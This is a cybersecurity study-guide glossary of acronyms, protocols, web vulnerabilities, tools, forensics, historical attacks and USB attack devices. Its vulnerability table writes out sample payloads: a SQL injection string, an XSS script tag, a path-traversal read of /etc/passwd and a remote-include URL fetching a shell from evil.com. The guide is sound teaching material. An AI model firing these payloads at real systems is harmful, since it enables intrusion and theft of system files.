# 📖 SECTION 13: GLOSSARY & ACRONYMS

---

## PART 1: SYSTEM CONCEPTS & TERMINOLOGY

### Operating System & Computing Terms

| Term | Definition | Example/Context |
|------|-----------|-----------------|
| **OOBE** | Out-of-Box Experience | Initial Windows setup (language, user account, WiFi) |
| **LTS** | Long Term Support | Ubuntu LTS (5 years) vs regular (9 months) |
| **FOSS/FLOSS** | Free Open Source Software | Linux, Apache, Firefox (source code inspectable) |
| **IANA** | Internet Assigned Numbers Authority | Manages IP addresses, ports, protocols globally |
| **Device Bricking** | Rendering hardware permanently unusable | Firmware corruption = "brick" device |
| **Ricing** | Customizing Linux desktop extensively | Security implications: custom configs exposing info |
| **FOO/Bar/Baz** | Programming placeholder names | Like "Example" or "Test" in code (from FUBAR) |
| **WYSIWYG** | What You See Is What You Get | Editors showing exact output appearance |
| **GUID** | Globally Unique Identifier | 128-bit identifier for Windows objects |
| **UUID** | Universally Unique Identifier | Similar to GUID, cross-platform |

### Government & Military Networks

| Network | Purpose | Classification |
|---------|---------|-----------------|
| **SIPRNet** | Secret Internet Protocol Router Network | US DoD SECRET classified info |
| **NIPRNet** | Non-classified Internet Protocol Router Network | US DoD unclassified network |
| **Classification** | Security hierarchy | UNCLASSIFIED < SECRET < TOP SECRET |

---

## PART 2: SECURITY & RISK ACRONYMS

### Core Security Framework

| Acronym | Full Form | Purpose/Context |
|---------|-----------|-----------------|
| **AAA** | Authentication, Authorization, Accounting | Verify user → grant access → log |
| **CIA Triad** | Confidentiality, Integrity, Availability | Information security foundation |
| **PoLP** | Principle of Least Privilege | User gets minimum needed access |
| **AES** | Advanced Encryption Standard | Symmetric encryption (256-bit standard) |
| **ARP** | Address Resolution Protocol | Maps IP → MAC (spoofing risk) |
| **AUP** | Acceptable Use Policy | Rules for system use |
| **MTTR** | Mean Time To Respond | Incident response speed KPI |
| **MTTD** | Mean Time To Detect | Incident detection speed KPI |
| **RTO** | Recovery Time Objective | Max acceptable downtime |
| **RPO** | Recovery Point Objective | Max acceptable data loss |
| **SLA** | Service Level Agreement | Uptime guarantee |

### Security Frameworks & Standards

| Acronym | Full Form | Focus |
|---------|-----------|-------|
| **NIST CSF** | National Institute of Standards & Technology Cybersecurity Framework | Risk guidance (Identify, Protect, Detect, Respond, Recover) |
| **ISO 27001** | Information Security Management System | Security standard certification |
| **CIS Controls** | Center for Internet Security Controls | 20 security best practices |
| **COBIT** | Control Objectives for IT & Related Technologies | IT governance framework |
| **PCI DSS** | Payment Card Industry Data Security Standard | Cardholder data protection (12 requirements) |

### Network & Infrastructure

| Acronym | Full Form | Definition |
|---------|-----------|-----------|
| **DPI** | Deep Packet Inspection | Examine packet contents for threats |
| **CDN** | Content Delivery Network | Speed + redundancy |
| **VPN** | Virtual Private Network | Encrypted tunnel |
| **VLAN** | Virtual Local Area Network | Network segmentation |
| **NAT** | Network Address Translation | Private → Public IP mapping |
| **SIEM** | Security Information & Event Management | Centralized logging & analysis |
| **EDR** | Endpoint Detection & Response | Computer-level threat detection |
| **IDS** | Intrusion Detection System | Detects attacks (alerts only) |
| **IPS** | Intrusion Prevention System | Blocks attacks automatically |
| **WAF** | Web Application Firewall | HTTP/HTTPS filtering |
| **NGFW** | Next-Generation Firewall | Firewall + DPI + awareness |

### Wireless & Mobile

| Acronym | Definition | Security |
|---------|-----------|----------|
| **WEP** | Wired Equivalent Privacy | **BROKEN** (obsolete) |
| **WPA/WPA2/WPA3** | Wi-Fi Protected Access | Standards (WPA3 newest) |
| **PMKID** | Pairwise Master Key Identifier | WPA2 attack vector |
| **WPS** | Wi-Fi Protected Setup | **INSECURE** (avoid) |
| **IMSI** | International Mobile Subscriber Identity | Phone identifier |

---

## PART 3: NETWORKING & PROTOCOLS

### Network Architecture

| Term | Definition | Example |
|------|-----------|---------|
| **OSI Model** | 7-layer communication model | Layer 1: Physical, Layer 7: Application |
| **TCP/IP** | Transmission Control Protocol / Internet Protocol | TCP (reliable) vs UDP (fast) |
| **DHCP** | Dynamic Host Configuration Protocol | Automatically assigns IPs |
| **DNS** | Domain Name System | Resolves domains to IPs |
| **DNSSEC** | DNS Security Extensions | Protects DNS integrity |
| **ARP** | Address Resolution Protocol | IP → MAC mapping |
| **NAT** | Network Address Translation | Private → Public IP |

### Important Protocols

```
RARP: Reverse ARP - MAC to IP (legacy)
TFTP: Trivial FTP - UDP 69, no auth, PXE boot
NTP: Network Time Protocol - UDP 123, amplification attacks
LLMNR: Link-Local Multicast Name Resolution - Windows (Responder attacks)
NBT-NS: NetBIOS Name Service - Legacy, credential harvesting
mDNS: Multicast DNS - Bonjour/Avahi, service discovery
CDP/LLDP: Cisco/Link Layer Discovery - Information leakage
```

### Email Protocols

| Protocol | Purpose | Encryption |
|----------|---------|-----------|
| **SMTP** | Sends emails | Optional TLS |
| **IMAP** | Sync across devices | Optional TLS |
| **POP3** | Download to device | Optional TLS |

---

## PART 4: WEB VULNERABILITIES & ATTACKS

### OWASP Top 10

```
1. Injection (SQLi, command injection)
2. Broken Authentication
3. Sensitive Data Exposure
4. XML External Entities (XXE)
5. Broken Access Control
6. Security Misconfiguration
7. Cross-Site Scripting (XSS)
8. Insecure Deserialization
9. Using Components with Known Vulnerabilities
10. Insufficient Logging & Monitoring
```

### Common Vulnerabilities

| Vulnerability | Description | Example |
|---|---|---|
| **SQLi** | SQL Injection | `' OR '1'='1` |
| **XSS** | Cross-Site Scripting | `<script>alert(1)</script>` |
| **CSRF** | Cross-Site Request Forgery | Force unintended request |
| **LFI** | Local File Inclusion | `?file=../../../../etc/passwd` |
| **RFI** | Remote File Inclusion | `?file=http://evil.com/shell.php` |
| **IDOR** | Insecure Direct Object Reference | Access `/user/124` directly |
| **XXE** | XML External Entity | XML bomb attacks |

### Web Testing Tools

| Tool | Type | Purpose |
|------|------|---------|
| **Burp Suite** | Comprehensive | Proxy, scanner, intruder |
| **Nikto** | Scanner | Automated web scanning |
| **OWASP ZAP** | Scanner | Free alternative to Burp |
| **Gobuster** | Fuzzer | Directory brute force |
| **FFUF** | Fuzzer | Fast web fuzzer |
| **sqlmap** | Automation | SQL injection exploitation |

---

## PART 5: OPERATING SYSTEMS & ARCHITECTURE

### Core Concepts

| Term | Definition | Security |
|------|-----------|----------|
| **Kernel Mode** | Privileged CPU mode | Direct hardware access |
| **User Mode** | Restricted CPU mode | Limited access |
| **Context Switch** | CPU switches processes | Overhead, side-channels |
| **Race Condition** | Concurrent unpredictable access | Vulnerability |
| **TOCTOU** | Time-Of-Check-Time-Of-Use | Classic race condition |
| **Stack** | Function call memory | Overflow risk |
| **Heap** | Dynamic memory | Overflow/use-after-free |
| **DLL** | Dynamic Link Library | Windows code sharing |

### Linux-Specific

| Term | Meaning | Security |
|------|---------|----------|
| **SUID** | Set User ID bit | Execute as owner |
| **LOLBins** | Living-off-the-Land Binaries | Use system tools for attacks |

### Memory Management

| Term | Purpose | Vulnerability |
|------|---------|----------------|
| **VM** | Virtual Memory | Paging, isolation |
| **MMU** | Memory Management Unit | Virtual → Physical translation |
| **TLB** | Translation Lookaside Buffer | Cache of translations |

---

## PART 6: CRYPTOGRAPHY & ENCRYPTION

### Encryption Algorithms

| Algorithm | Type | Key Size | Status |
|-----------|------|----------|--------|
| **AES** | Symmetric | 256-bit | Secure standard |
| **RSA** | Asymmetric | 2048+ bit | Secure |
| **ECC** | Asymmetric | 256-bit | Efficient |
| **DES** | Symmetric | 56-bit | **BROKEN** |
| **3DES** | Symmetric | 168-bit | Legacy |

### Hashing Algorithms

| Algorithm | Output | Status |
|-----------|--------|--------|
| **SHA-256** | 256-bit | Secure |
| **SHA-512** | 512-bit | Secure |
| **SHA-1** | 160-bit | **DEPRECATED** |
| **MD5** | 128-bit | **BROKEN** |

### Cryptography Concepts

| Term | Definition |
|------|-----------|
| **Symmetric Crypto** | Same key encrypts & decrypts (AES) |
| **Asymmetric Crypto** | Public/private key pair (RSA, ECC) |
| **Digital Signature** | Proves authenticity & integrity |
| **PKI** | Certificate authority infrastructure |
| **OpenSSL** | Encryption library/tool |
| **GPG** | GNU Privacy Guard (file encryption) |

---

## PART 7: FORENSICS & LOGGING

### Forensic Tools

| Tool | Purpose | Type |
|------|---------|------|
| **FTK Imager** | Capture evidence | Memory/disk |
| **Autopsy** | Analyze evidence | GUI browser |
| **Volatility** | Memory analysis | Extract processes |
| **EnCase** | Commercial forensics | Professional suite |
| **X-Ways** | Advanced analysis | Hex editor |
| **SIFT** | SANS toolkit | Live analysis |
| **Paladin** | Portable forensics | Bootable USB |
| **CAINE** | Linux forensics | Integrated suite |

### Forensic Concepts

| Concept | Definition |
|---------|-----------|
| **IOCs** | Indicators of Compromise (hashes, IPs, URLs) |
| **Locard's Principle** | Every contact leaves trace |
| **Write Blocker** | Hardware preventing disk writes |
| **Slack Space** | Space between file end & cluster |
| **File Carving** | Recover deleted files |
| **Timeline** | Temporal event correlation |
| **Super Timeline** | Combined timeline from all sources |
| **Chain of Custody** | Evidence documentation |

---

## PART 8: CLOUD & INFRASTRUCTURE

### Cloud Services

| Service | Type | Example |
|---------|------|---------|
| **IaaS** | Infrastructure | AWS EC2, Azure VMs |
| **PaaS** | Platform | AWS Lambda, Heroku |
| **SaaS** | Software | Salesforce, Microsoft 365 |

### APIs & Protocols

| Term | Definition |
|------|-----------|
| **API** | Application Programming Interface |
| **REST** | Representational State Transfer |
| **GraphQL** | Query language for APIs |
| **CDN** | Content Delivery Network |

### Anonymization

| Tool | Type | Method |
|------|------|--------|
| **VPN** | Tunnel | Encrypt & route traffic |
| **Tor** | Network | Multi-hop anonymization |
| **I2P** | Network | Garlic routing |
| **SOCKS5** | Proxy | Route through intermediary |
| **Obfs4** | Steganography | Bypass censorship |

---

## PART 9: EMERGING & ADVANCED THREATS

### AI/ML Attacks

| Attack | Definition |
|--------|-----------|
| **Adversarial ML** | Fool AI with crafted inputs |
| **Data Poisoning** | Corrupt training data |
| **Model Theft** | Steal trained models |
| **Prompt Injection** | Malicious AI prompts |

### Hardware Attacks

| Attack | Mechanism |
|--------|-----------|
| **Side-Channel** | Exploit physical leaks (power, timing) |
| **Rowhammer** | Flip DRAM bits via repeated access |
| **Cold Boot** | Extract RAM after shutdown |
| **Deepfake** | AI-generated synthetic media |
| **TEMPEST** | EM emanation capture |

### Cryptocurrency

| Attack | Definition |
|--------|-----------|
| **Crypto Clipping** | Replace crypto address |
| **Crypto Skimming** | Intercept cryptocurrency |
| **51% Attack** | Control mining majority |

---

## PART 10: KEYBOARD SHORTCUTS & USB ATTACKS

### Linux/Bash Shortcuts

| Shortcut | Function |
|----------|----------|
| **Ctrl + A** | Start of line |
| **Ctrl + E** | End of line |
| **Ctrl + L** | Clear screen |
| **Ctrl + R** | Reverse history search |
| **Ctrl + U** | Cut before cursor |
| **Ctrl + K** | Cut after cursor |
| **Alt + B** | Previous word |
| **Alt + F** | Next word |
| **Ctrl + W** | Delete word |
| **Ctrl + Y** | Paste last cut |

### USB Hardware Attacks

#### USB Rubber Ducky
- Keystroke injection device
- Programmable payloads
- Example: PowerShell download & execute

#### Bash Bunny
- Multi-mode attack platform
- QuickCreds, Responder payloads
- LED status indicators

#### BadUSB
- Firmware reprogramming
- Keyboard spoofing
- Network MITM capability
- Data exfiltration

#### USB Killer
- Charges capacitors
- Discharges -200V to destroy hardware
- Defense: Disable USB ports

#### USB Data Blocker
- Power-only adapter
- Blocks data transfer
- Safe charging only

---

## PART 11: HISTORICAL ATTACKS & ACTORS

### Famous Attacks

| Attack | Year | Impact |
|--------|------|--------|
| **NotPetya** | 2017 | $10B+ wiper (MeDoc supply chain) |
| **Stuxnet** | 2010 | Nuclear centrifuge destruction |
| **WannaCry** | 2017 | Ransomware (EternalBlue) |
| **Shadow Brokers** | 2016-17 | NSA tool leaks |

### NSA Tools Leaked

```
EternalBlue: SMB vulnerability (Windows 7-10)
EternalRomance: SMB exploit (earlier Windows)
DoublePulsar: Backdoor implant after exploit
```

### Notable Figures

| Person | Known For |
|--------|-----------|
| **Chelsea Manning** | Leaked 750K docs to WikiLeaks |
| **Edward Snowden** | NSA surveillance revelation |
| **Kevin Mitnick** | Social engineering expert |

---

## PART 12: SECURITY TOOLS & FRAMEWORKS

### Penetration Testing

| Tool | Type | Use |
|------|------|-----|
| **Metasploit** | Framework | 1000+ exploits |
| **Msfvenom** | Payload | Standalone generation |
| **Burp Suite** | Web proxy | HTTP interception |
| **Nmap** | Scanner | Port discovery |
| **Hashcat** | Cracker | GPU password cracking |
| **Hydra** | Cracker | Login brute force |

### Vulnerable Labs

| Lab | Difficulty | Type |
|-----|-----------|------|
| **Metasploitable** | Beginner | Exploitation practice |
| **DVWA** | Beginner | Web security |
| **WebGoat** | Beginner | OWASP learning |
| **VulnHub** | Variable | Community boxes |
| **HackTheBox** | Intermediate+ | Online CTF |
| **TryHackMe** | Beginner+ | Guided learning |

---

## PART 13: SECURITY AXIOMS

### Core Principles

```
"Trust nobody" - Assume breach, verify everything

"Defense in Depth" - Multiple security layers

"Physical access is total access" - Protect hardware

"Compliance ≠ Security" - Regulations are minimum

"Security through obscurity is not security" - Proper encryption wins

"Users are the weakest link" - Training critical

"There is no cloud" - Cloud = someone else's computer

"The bigger, the more insecure" - Complexity = vulnerability
```

---

## PART 14: ADVANCED CONCEPTS

### Polyglot Files

```
Definition: Valid in multiple formats

Examples:
- PDF + ZIP hybrid
- Image with embedded code
- Archive with image header

Security: Bypass file type checks, hide malware
```

### HTTP & Web Concepts

#### HTTP Methods

```
Safe: GET, HEAD, OPTIONS (don't modify server)
Idempotent: GET, HEAD, PUT, DELETE (same result if repeated)
Non-idempotent: POST, PATCH (result changes)

Security: CSRF exploits non-safe methods
```

#### Stateless HTTP & Cookies

```
Problem: HTTP doesn't remember you between requests

Solution: Cookies
- Server sends token
- Browser stores & sends with every request
- Server recognizes returning user

Security risks:
- Steal cookie = become that user
- No HttpOnly = JavaScript can read
- No Secure = Sent unencrypted
```

### Traffic Direction

```
INGRESS: Incoming (outside → inside)
- Usually heavily filtered

EGRESS: Outgoing (inside → outside)  
- Often overlooked
- Where exfiltration happens
- "Attackers need ingress for access but egress for profit"
```

---

## COMMONLY CONFUSED TERMS

| Term 1 | Term 2 | Difference |
|--------|--------|-----------|
| **Encoding** | **Encryption** | Representation vs Protection |
| **Authentication** | **Authorization** | Identity vs Permissions |
| **Vulnerability** | **Exploit** | Weakness vs Attack code |
| **HIDS** | **NIDS** | Host vs Network IDS |
| **Stateful** | **Stateless** | Connection tracking vs Packets |
| **Ingress** | **Egress** | Incoming vs Outgoing |

---

## MOVIES WITH SECURITY THEMES

| Movie | Year | Theme |
|-------|------|-------|
| **WarGames** | 1983 | War dialing, WOPR, "Shall we play a game?" |
| **Tron** | 1982 | Digital world, MCP AI |
| **Sneakers** | 1992 | Social engineering, "My voice is my passport" |
| **The Matrix** | 1999 | Reality, red pill/blue pill |
| **Hackers** | 1995 | Hacker culture, "Hack the planet!" |
| **Jurassic Park** | 1993 | "It's a Unix system!" (actually IRIX), Nedry backdoor |
| **Mr. Robot** | Series | Realistic hacking, Metasploit, fsociety |
| **Black Mirror** | Series | Tech dystopias, webcam RAT, IoT |
| **Die Hard** | 1988 | Building security, social engineering |
| **Disclosure** | 1994 | Corporate espionage, insider threats |

---

## PENETRATION TESTING METHODOLOGY

### Target Classification

```
PRIMARY: Direct objective
- Domain Controller for AD compromise
- Focus most resources

SECONDARY: Information gathering
- HR systems for employee names
- Supports primary attack

TERTIARY: Easy wins, distraction
- Old WordPress blog
- Initial foothold or noise
```

### Demonstrating Impact

```
BAD: "I found SQL injection"
GOOD: "I found SQL injection and downloaded 
       50,000 customer credit card numbers"

Key: Translate technical to business consequences
```

---

## STUDY CHECKLIST - SECTION 13

### Acronyms & Definitions
- [ ] Know 50+ security acronyms
- [ ] Understand framework purposes (NIST, ISO, CIS)
- [ ] Identify vulnerability types
- [ ] Explain encryption algorithms

### Network & Protocols
- [ ] OSI model layers
- [ ] TCP vs UDP differences
- [ ] Common protocols (DNS, DHCP, ARP)
- [ ] Wireless standards (WEP, WPA, WPA3)

### Tools & Techniques
- [ ] Metasploit workflow
- [ ] Burp Suite usage
- [ ] Forensic tools
- [ ] Password cracking tools

### Concepts
- [ ] Understand ingress vs egress
- [ ] Explain polyglot files
- [ ] Know security axioms
- [ ] Understand HTTP statelessness

### Historical Knowledge
- [ ] Famous attacks (Stuxnet, WannaCry, etc.)
- [ ] NSA tools (EternalBlue, DoublePulsar)
- [ ] Notable figures (Manning, Snowden, Mitnick)

### Physical Security
- [ ] USB hardware attacks
- [ ] Cold boot attacks
- [ ] Side-channel attacks
- [ ] Physical bypass techniques

---

**Total Study Items:** 400+ acronyms, terms, and concepts